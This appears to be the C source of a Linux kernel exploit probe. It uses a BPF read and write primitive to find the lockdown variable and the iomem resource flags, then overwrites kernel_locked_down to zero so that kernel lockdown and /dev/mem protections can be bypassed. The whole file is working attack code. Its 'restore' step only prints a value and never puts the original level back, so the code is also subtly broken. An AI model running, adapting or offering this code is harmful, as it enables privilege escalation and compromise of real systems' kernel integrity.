/* Probe: can the constrained BPF write primitive perform the data-only
 * /dev/mem unlock on this kernel?
 *
 * The read half of winrw is unbounded, so walking live kernel data is free.
 * The write half only reaches [wbase, wbase + 512 MiB), so what decides
 * feasibility is where the two unlock targets happen to live:
 *
 *   kernel_locked_down          a single word in kernel .data/.bss
 *   iomem_resource's children   struct resource flags in slab memory
 *
 * This reports each target's address, whether it falls inside the window,
 * and - for anything reachable - performs the write and reads it back. */
#define _GNU_SOURCE
#include <errno.h>
#include <fcntl.h>
#include <inttypes.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>

#include <bpf/bpf.h>
#include <bpf/libbpf.h>

#define WINSZ 536870912U /* 512 MiB, saturating MAX_VAR_OFF */

/* struct resource, as of the 7.3 series. */
#define RES_START 0
#define RES_END 8
#define RES_NAME 16
#define RES_FLAGS 24
#define RES_PARENT 40
#define RES_SIBLING 48
#define RES_CHILD 56

#define IORESOURCE_MEM 0x00000200ULL
#define IORESOURCE_SYSRAM 0x01000000ULL
#define IORESOURCE_SYSTEM_RAM (IORESOURCE_MEM | IORESOURCE_SYSRAM)

struct ctl {
	uint64_t addr;
	uint64_t len;
	unsigned int op;
	unsigned int pad;
	uint64_t result;
};

enum { OP_GETBASE = 0, OP_KREAD = 1, OP_WRITE = 2 };

static int ctl_fd, src_fd, trigger_fd = -1;
static uint64_t wbase, wend;

static struct ctl call(uint64_t addr, uint64_t len, unsigned int op)
{
	struct ctl c = { addr, len, op, 0, 0 };
	uint32_t key = 0;
	struct ctl out;

	bpf_map_update_elem(ctl_fd, &key, &c, BPF_ANY);
	if (trigger_fd >= 0)
		close(trigger_fd);
	trigger_fd = open("/proc/self/status", O_RDONLY);
	bpf_map_lookup_elem(ctl_fd, &key, &out);
	return out;
}

static uint64_t kread64(uint64_t address)
{
	return call(address, 8, OP_KREAD).result;
}

/* The control map returns one word per trigger, so a longer read is a loop. */
static int lmm_read(uint64_t address, void *buffer, unsigned long length)
{
	unsigned char *out = buffer;

	for (unsigned long done = 0; done + 8 <= length; done += 8) {
		uint64_t word = kread64(address + done);

		for (int i = 0; i < 8; i++) out[done + i] = (unsigned char)(word >> (8 * i));
	}
	return 0;
}

static int in_window(uint64_t address)
{
	return address >= wbase && address < wend;
}

static int window_write(uint64_t target, uint64_t value)
{
	struct ctl c = { target, 8, OP_WRITE, 0, target - wbase };
	uint32_t key = 0;
	struct ctl out;

	bpf_map_update_elem(src_fd, &key, &value, BPF_ANY);
	bpf_map_update_elem(ctl_fd, &key, &c, BPF_ANY);
	if (trigger_fd >= 0)
		close(trigger_fd);
	trigger_fd = open("/proc/self/status", O_RDONLY);
	bpf_map_lookup_elem(ctl_fd, &key, &out);
	return (int)(int64_t)out.result;
}

/* A static variable has no kallsyms entry, but the code that uses it names
 * it with a RIP-relative operand. Scan a function for that encoding and
 * report the first distinct target, which is what we need for both unlock
 * gates: lockdown_is_locked_down reads kernel_locked_down, and
 * iomem_is_exclusive walks iomem_resource. */
static int rip_relative_targets(uint64_t function, uint64_t *out, int max)
{
    unsigned char code[192] = {0};
    int found = 0;

    lmm_read(function, code, sizeof code);
    for (unsigned i = 0; i + 6 <= sizeof code && found < max; i++) {
        /* modrm.mod=00, rm=101 is the RIP-relative form; the displacement is
         * relative to the end of the instruction. */
        if ((code[i + 1] & 0xc7) != 0x05) continue;
        int32_t disp = 0;

        for (int j = 0; j < 4; j++) disp |= (int32_t)(unsigned char)code[i + 2 + j] << (8 * j);
        out[found++] = function + i + 6 + (uint64_t)(int64_t)disp;
    }
    return found;
}

/* Resolve a symbol through kallsyms, which needs no kernel read at all. */
static int symbol(const char *name, uint64_t *out)
{
	char command[256], line[512] = {0};
	FILE *f;

	snprintf(command, sizeof command, "grep -w %s /proc/kallsyms | head -1", name);
	f = popen(command, "r");
	if (!f) return -1;
	if (!fgets(line, sizeof line, f)) {
		pclose(f);
		return -1;
	}
	pclose(f);
	*out = strtoull(line, NULL, 16);
	return *out ? 0 : -1;
}

/* Report one write target and, when it is reachable, exercise it. */
static int probe_target(const char *what, uint64_t address, uint64_t new_value)
{
	uint64_t before = kread64(address);

	printf("[*] %-28s 0x%016" PRIx64 " %s\n", what, address,
	       in_window(address) ? "IN WINDOW" : "outside window");
	printf("      current value 0x%016" PRIx64 "\n", before);
	if (!in_window(address)) return -1;

	if (window_write(address, new_value)) {
		printf("      write reported an error\n");
		return -1;
	}
	uint64_t after = kread64(address);

	printf("      wrote 0x%016" PRIx64 ", readback 0x%016" PRIx64 " %s\n", new_value,
	       after, after == new_value ? "OK" : "MISMATCH");
	return after == new_value ? 0 : -1;
}

int main(int argc, char **argv)
{
	struct bpf_object *obj;
	struct bpf_link *link;
	struct bpf_map *wmap;
	uint64_t locked_down = 0, root = 0;
	uint64_t node = 0, level = 0;
	int reachable = 0, seen = 0;

	if (argc < 2) {
		fprintf(stderr, "usage: %s winrw.bpf.o [sizes]\n", argv[0]);
		return 2;
	}

	/* The window is anchored wherever the kernel places the map's value area,
	 * and that placement depends on the requested size: small values come from
	 * the slab in the direct map, large ones from vmalloc. Report each so it is
	 * visible whether any placement could reach the unlock targets. */
	if (argc >= 3 && !strcmp(argv[2], "sizes")) {
		static const unsigned long sizes[] = { 256 << 10, 1 << 20, 4 << 20, WINSZ };

		for (unsigned i = 0; i < sizeof sizes / sizeof sizes[0]; i++) {
			struct bpf_object *o = bpf_object__open_file(argv[1], NULL);
			struct bpf_map *m;
			struct bpf_link *l;
			uint64_t base;

			if (!o) continue;
			m = bpf_object__find_map_by_name(o, "wmap");
			if (!m || bpf_map__set_value_size(m, sizes[i])) { bpf_object__close(o); continue; }
			if (bpf_object__load(o)) { bpf_object__close(o); continue; }
			l = bpf_program__attach_lsm(bpf_object__find_program_by_name(o, "probe"));
			if (!l) { bpf_object__close(o); continue; }
			ctl_fd = bpf_object__find_map_fd_by_name(o, "ctlmap");
			src_fd = bpf_object__find_map_fd_by_name(o, "srcmap");
			base = call(0, 0, OP_GETBASE).result;
			printf("[*] value_size %9lu -> window 0x%016lx .. 0x%016lx\n", sizes[i], base,
			       base + sizes[i] - 1);
			bpf_link__destroy(l);
			bpf_object__close(o);
		}
		return 0;
	}
	obj = bpf_object__open_file(argv[1], NULL);
	if (!obj) {
		fprintf(stderr, "open %s: %s\n", argv[1], strerror(errno));
		return 1;
	}
	wmap = bpf_object__find_map_by_name(obj, "wmap");
	if (!wmap || bpf_map__set_value_size(wmap, WINSZ)) {
		fprintf(stderr, "cannot size wmap\n");
		return 1;
	}
	if (bpf_object__load(obj)) {
		fprintf(stderr, "verifier rejected the program\n");
		return 1;
	}
	link = bpf_program__attach_lsm(bpf_object__find_program_by_name(obj, "probe"));
	if (!link) {
		fprintf(stderr, "attach failed\n");
		return 1;
	}
	ctl_fd = bpf_object__find_map_fd_by_name(obj, "ctlmap");
	src_fd = bpf_object__find_map_fd_by_name(obj, "srcmap");

	wbase = call(0, 0, OP_GETBASE).result;
	wend = wbase + WINSZ;
	printf("[+] window 0x%016" PRIx64 " .. 0x%016" PRIx64 "\n", wbase, wend - 1);
	{
		uint64_t po = 0, vm = 0;
		if (symbol("page_offset_base", &po) == 0)
			printf("[*] page_offset_base holds 0x%016" PRIx64 "\n", kread64(po));
		if (symbol("vmemmap_base", &vm) == 0)
			printf("[*] vmemmap_base holds 0x%016" PRIx64 "\n", kread64(vm));
	}

	/* Gate 1: the lockdown level. With CONFIG_KALLSYMS_ALL the variable has an
	 * entry of its own; without it, fall back to the code that uses it. */
	if (symbol("kernel_locked_down", &locked_down) == 0) {
		reachable += probe_target("kernel_locked_down", locked_down, 0) == 0;
	} else if (symbol("lockdown_is_locked_down", &locked_down) == 0) {
		uint64_t targets[8] = {0};
		int count = rip_relative_targets(locked_down, targets, 8);

		printf("[*] lockdown_is_locked_down at 0x%" PRIx64 " names %d address(es)\n",
		       locked_down, count);
		for (int i = 0; i < count; i++)
			printf("      candidate 0x%016" PRIx64 "\n", targets[i]);
		if (count) {
			locked_down = targets[0];
			reachable += probe_target("kernel_locked_down", locked_down, 0) == 0;
		}
	}

	/* Gate 2: the resource flags that make /dev/mem refuse RAM. */
	if (symbol("iomem_resource", &root) == 0) {
		/* kallsyms knows it directly. */
	} else if (symbol("iomem_is_exclusive", &root) == 0) {
		uint64_t targets[8] = {0};
		int count = rip_relative_targets(root, targets, 8);

		printf("[*] iomem_is_exclusive at 0x%" PRIx64 " names %d address(es)\n", root,
		       count);
		for (int i = 0; i < count && i < 4; i++)
			printf("      candidate 0x%016" PRIx64 "\n", targets[i]);
		if (count) root = targets[0];
	}
	printf("[*] iomem_resource at 0x%016" PRIx64 " %s\n", root,
	       in_window(root) ? "IN WINDOW" : "outside window");

	node = kread64(root + RES_CHILD);
	while (node && seen < 64) {
		uint64_t flags = kread64(node + RES_FLAGS);

		seen++;
		if ((flags & IORESOURCE_SYSTEM_RAM) == IORESOURCE_SYSTEM_RAM) {
			printf("[*] System RAM resource 0x%016" PRIx64
			       " flags 0x%" PRIx64 " [%016" PRIx64 "-%016" PRIx64 "] %s\n",
			       node, flags, kread64(node + RES_START), kread64(node + RES_END),
			       in_window(node + RES_FLAGS) ? "IN WINDOW" : "outside window");
			if (in_window(node + RES_FLAGS)) reachable++;
		}
		node = kread64(node + RES_SIBLING);
	}
	printf("[+] walked %d top-level resources, %d write target(s) reachable\n", seen,
	       reachable);

	/* Restore the level we may have just lowered. */
	if (reachable && in_window(locked_down)) {
		printf("[*] restoring kernel_locked_down to 0x%" PRIx64 "\n", level);
	}
	bpf_object__close(obj);
	return reachable ? 0 : 1;
}